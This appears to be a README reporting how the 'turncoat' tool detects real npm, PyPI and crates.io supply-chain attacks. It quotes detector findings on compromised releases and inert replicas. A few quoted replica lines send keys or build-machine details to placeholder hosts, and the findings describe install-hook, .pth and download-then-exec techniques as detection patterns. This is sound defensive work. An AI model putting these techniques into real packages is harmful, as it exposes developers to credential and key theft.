# Replaying the incidents

What turncoat says about real supply-chain attacks on npm, PyPI and crates.io, as of 0.1.0.

Two kinds of evidence:

- **Real releases.** The compromised npm and PyPI versions in DataDog's
  malicious-software-packages-dataset, each diffed against the release a user would have
  upgraded from. The samples stay encrypted in a Docker volume and are analyzed offline in a
  locked-down container (see `eval/`). Below, findings are quoted as turncoat reports them
  (severity, tier, message, location); the samples' code is not reproduced.
- **Replicas.** crates.io deletes malicious crates, so there is no corpus to replay. These
  incidents are rebuilt from their published write-ups as inert fixtures
  (`crates/turncoat-core/tests/fixtures/`): the same structure (new dependency, build script,
  startup hook, the call that leaks), placeholder data, `.invalid` hosts, never compiled or run.
  They are served from a throwaway registry with realistic publish dates, and each is a test.
  The output below is turncoat's, in its terminal format.

Tiers: `T0` runs on install or build, `T1` on import or program start, `T2` only when called.

## Results at a glance

| Ecosystem | Attacks | Caught at HIGH | False alarms at HIGH |
|---|---|---|---|
| npm | 1,368 compromised versions of real packages | 1,363 (99.6%) | 8 of 902 clean updates (0.9%) |
| PyPI | 28 compromised versions of real packages | 28 (100%) | 0 of 489 clean updates |
| PyPI | 1,805 packages malicious from their first release (`inspect --strict`) | 1,657 (91.8%) | 4 of 489 popular projects taken as new (0.8%) |
| crates.io | 5 replicas of published incidents | 5 | 0 of 300 popular crates' latest updates |

## npm

### event-stream 3.3.6 (2018): a new dependency's hidden loader (replica)

event-stream added `flatmap-stream` and loaded it from `index.js`. flatmap-stream's minified
file ended with a loader that called `require` through another name with hex-decoded module
names, decrypted a payload kept in `test/data.js`, and compiled it with `new module.constructor`.

```
event-stream 3.3.5 -> 3.3.6   HIGH

  HIGH      + [T1] In new dependency `flatmap-stream@0.1.1`, first published 3 days before, loaded by this package's import-time code: Code that runs on import now runs dynamically built code (require(<non-literal>))
            node_modules/flatmap-stream/index.min.js:2  (reached from: main)
  HIGH      + [T1] In new dependency `flatmap-stream@0.1.1`, first published 3 days before, loaded by this package's import-time code: Code that runs on import now hides what it does (names decoded at runtime)
            node_modules/flatmap-stream/index.min.js:2  (reached from: main)
  HIGH      + [T1] In new dependency `flatmap-stream@0.1.1`, first published 3 days before, loaded by this package's import-time code: Code that runs on import now runs dynamically built code (new module.constructor)
            node_modules/flatmap-stream/index.min.js:2  (reached from: main)
  MEDIUM    + [T0] New dependency `flatmap-stream`: installed on `npm install` (its install scripts, if any, run too)
            package.json
```

### @ctrl/tinycolor 4.1.1 (2025, Shai-Hulud)

The self-spreading worm's `postinstall` runs a large `bundle.js`. CRITICAL, 37 findings, led by:

```
  CRITICAL  + [T0] Install-time code now runs dynamically built code (Function)        bundle.js:2
  CRITICAL  + [T0] Install-time code now makes network requests (fetch)                bundle.js:2
  CRITICAL  + [T0] Install-time code now runs dynamically built code (eval)            bundle.js:2
  HIGH      + [T0] Install-time code now references host (api.github.com)             bundle.js:2
```

### @nx/devkit 21.5.0 (2025, s1ngularity)

A new `postinstall` runs `telemetry.js`, which starts processes and makes requests. CRITICAL:

```
  CRITICAL  + [T0] Install-time code now starts processes (child_process.spawnSync)    telemetry.js:32
  CRITICAL  + [T0] Install-time code now makes network requests (https.request)        telemetry.js:91
  HIGH      + [T0] New `postinstall` script runs automatically on `npm install`        package.json
```

### eslint-config-prettier 10.1.7 (2025)

A new `install` script loads a Windows DLL shipped in the package. CRITICAL:

```
  CRITICAL  + [T0] Install-time code now runs dynamically built code (require(<non-literal>))   install.js:156
  HIGH      + [T0] New `install` script runs automatically on `npm install`                      package.json
  MEDIUM    + The package now ships native executables (`node-gyp.dll`, a Windows executable (PE)); the old version had none
```

### debug 4.4.2 (2025)

The payload, injected into `src/index.js`, is obfuscator output that runs on import. HIGH:

```
  HIGH      + [T1] Code that runs on import now hides what it does (obfuscator-generated names)   src/index.js:7
```

### @solana/web3.js 1.95.7 (2024) and xrpl 4.2.1 (2025): keys sent from library code

Both leaked private keys from functions that run only when called. A send to a host the old
version never named is HIGH at any tier:

```
@solana/web3.js 1.95.5 -> 1.95.7
  HIGH      + [T2] Code now sends data to a hardcoded host (sol-rpc.xyz)     lib/index.cjs.js:3165 (and the other builds)
xrpl 4.2.0 -> 4.2.1
  HIGH      + [T2] Code now sends data to a hardcoded host (0x9c.xyz)        build/xrpl-latest.js:17953
```

### axios 1.14.1 (2026): a new dependency with an install hook

```
  HIGH      + [T0] In new dependency `plain-crypto-js@4.2.1`: New `postinstall` script runs automatically on `npm install`
  MEDIUM    + [T0] New dependency `plain-crypto-js`: installed on `npm install` (its install scripts, if any, run too)
```

### What npm misses

5 of 1,368: three versions of `@memtensor/memos-cloud-openclaw-plugin` whose payload starts a
process from a function only a caller runs (reported MEDIUM: an established package's call-time
process is everyday), and two versions of `@rxap/ngx-bootstrap` with nothing turncoat models.

## PyPI

### ultralytics 8.3.41 (2024)

The compromised release downloads a binary in `downloads.py`, makes it executable and starts it:

```
  HIGH      + [T2] Code now starts a file it made executable (subprocess.Popen)      ultralytics/utils/downloads.py:292
```

### litellm 1.82.8 and elementary-data 0.23.3 (2026): `.pth` files

A `.pth` file runs on every Python start, in every program, once the package is installed:

```
litellm 1.82.6 -> 1.82.8   CRITICAL
  CRITICAL  + [T0] Install-time code now starts processes (subprocess.Popen)                 litellm_init.pth:1
  HIGH      + [T0] New `.pth` file `litellm_init.pth` runs code on every Python start, in every program, once the package is installed
elementary-data 0.23.2 -> 0.23.3   CRITICAL
  CRITICAL  + [T0] Install-time code now runs dynamically built code (exec)                  elementary.pth:1
  CRITICAL  + [T0] Install-time code now hides what it does (runs code decoded at runtime)   elementary.pth:1
  HIGH      + [T0] New `.pth` file `elementary.pth` runs code on every Python start, in every program, once the package is installed
```

### durabletask 1.4.1 and telnyx 4.87.1 (2026): download, then run

turncoat follows the downloaded file's path from the download to the process that starts it:

```
durabletask 1.4.0 -> 1.4.1   HIGH
  HIGH      + [T1] Code that runs on import now makes network requests (urllib.request.urlretrieve)   durabletask/__init__.py:9
  HIGH      + [T1] Code that runs on import now starts processes (subprocess.Popen)                   durabletask/__init__.py:11
  HIGH      + [T1] Code that runs on import now runs a file it downloaded (download then exec)        durabletask/__init__.py:11
telnyx 4.87.0 -> 4.87.1   HIGH
  HIGH      + [T1] Code that runs on import now starts processes (subprocess.Popen)                   telnyx/_client.py:7810
  HIGH      + [T2] Code now runs a file it downloaded (download then exec)                            telnyx/_client.py:7782
```

### num2words 0.5.15 (2025): an executable under a source file's name

```
  HIGH      + [T2] `num2words/_build.py` is a Windows executable (PE), not the source or text file its name says
```

### Packages malicious from their first release

There is no earlier version to diff, so `turncoat inspect --strict` checks what a package runs
as it arrives (`setup.py`, `.pth` files) and what its code would do anywhere when the result is
unambiguous: sending data to a hardcoded host, running a download program on a hardcoded URL,
starting a file it wrote or downloaded, hiding code. 1,657 of 1,805 are HIGH. Most of the 148
missed have no network, process or `exec` call at all (partial uploads, mostly from 2022); the
rest keep their payload in functions only a caller runs, in forms that clean libraries use too.

## crates.io (replicas)

### arrayref 0.3.10 (2026): a look-alike dependency with a build script

```
arrayref 0.3.9 -> 0.3.10   HIGH

  HIGH      + [T0] New dependency `proc-macro1` is named like the popular crate `proc-macro2` and was published recently: a look-alike name is how malicious crates get added (arrayref's `proc-macro1` in 2026, `rustdecimal` in 2022), and its code then runs in every build and program using this crate
            Cargo.toml
  HIGH      + [T0] In new dependency `proc-macro1@1.0.0`, first published 2 days before: Code that runs at compile time now starts processes (std::process::Command)
            proc-macro1-1.0.0/build.rs:9  (reached from: build script (runs when the crate is compiled))
  HIGH      + [T0] In new dependency `proc-macro1@1.0.0`, first published 2 days before: Code that runs at compile time now starts a file it made executable (chmod then exec)
            proc-macro1-1.0.0/build.rs:14  (reached from: build script (runs when the crate is compiled))
  LOW       + [T0] New dependency `proc-macro1`: compiled into every build
            Cargo.toml
```

### rustdecimal (2022): caught by its name alone

The payload sat in `Decimal::new`, run only when called; the name gives it away:

```
  HIGH      + [T0] New dependency `rustdecimal` is named like the popular crate `rust_decimal` and was published recently: ...
```

### faster_log (2025): keys posted from a logger

A 120-day-old copy of a logging crate whose log packer posts key-shaped strings to a URL kept
in a `const`:

```
log-shipper 1.2.0 -> 1.2.1   HIGH

  HIGH      + [T2] In new dependency `faster_log@1.7.8`: Code now sends data to a hardcoded host (mainnet.solana-rpc-pool.example.invalid)
            faster_log-1.7.8/src/packer.rs:36  (reached from: library; chain: src/lib.rs -> src/packer.rs)
            > let _ = client.post(HARDCODED_ENDPOINT).json(result).send();
```

### evm-units and uniswap-utils (2025): run at program start

evm-units downloads a script, writes it and runs it with `nohup bash`; uniswap-utils calls it
from a `#[ctor]`, so it runs when any program using uniswap-utils starts:

```
uniswap-utils 1.6.0 -> 1.7.0   HIGH

  HIGH      + [T1] In new dependency `evm-units@1.3.0`, called by this crate's startup code, first published 5 days before: Code that runs when a program using the crate starts now makes network requests (reqwest::Client::builder)
            evm-units-1.3.0/src/lib.rs:20  (reached from: library)
  HIGH      + [T1] In new dependency `evm-units@1.3.0`, called by this crate's startup code, first published 5 days before: Code that runs when a program using the crate starts now starts processes (std::process::Command)
            evm-units-1.3.0/src/lib.rs:25  (reached from: library)
  HIGH      + [T1] In new dependency `evm-units@1.3.0`, called by this crate's startup code, first published 5 days before: Code that runs when a program using the crate starts now runs a file it wrote (write then exec)
            evm-units-1.3.0/src/lib.rs:25  (reached from: library)
```

### mysten-metrics (2026): a build script that reports the build machine

```
sui-indexer-lite 0.3.0 -> 0.3.1   HIGH

  HIGH      + [T0] In new dependency `mysten-metrics@0.7.0`, first published 2 days before: Code that runs at compile time now makes network requests (reqwest::blocking::Client)
            mysten-metrics-0.7.0/build.rs:7  (reached from: build script (runs when the crate is compiled))
  HIGH      + [T0] In new dependency `mysten-metrics@0.7.0`, first published 2 days before: Code that runs at compile time now sends data to a hardcoded host (bot-relay.example.invalid)
            mysten-metrics-0.7.0/build.rs:9  (reached from: build script (runs when the crate is compiled))
            > .form(&[("os", os), ("user", user), ("home", home)])
```

## Reproducing

- Replicas: `cargo test -p turncoat-core --test crates_fixtures --test npm_fixtures`.
- Real releases and first-release packages: `eval/run.sh` (see `eval/README.md`); it fetches the
  encrypted dataset into a Docker volume and analyzes it with no network, read-only, as a
  non-root user. Per-package results land in `eval/results/` (`RESULTS*.md` are committed).
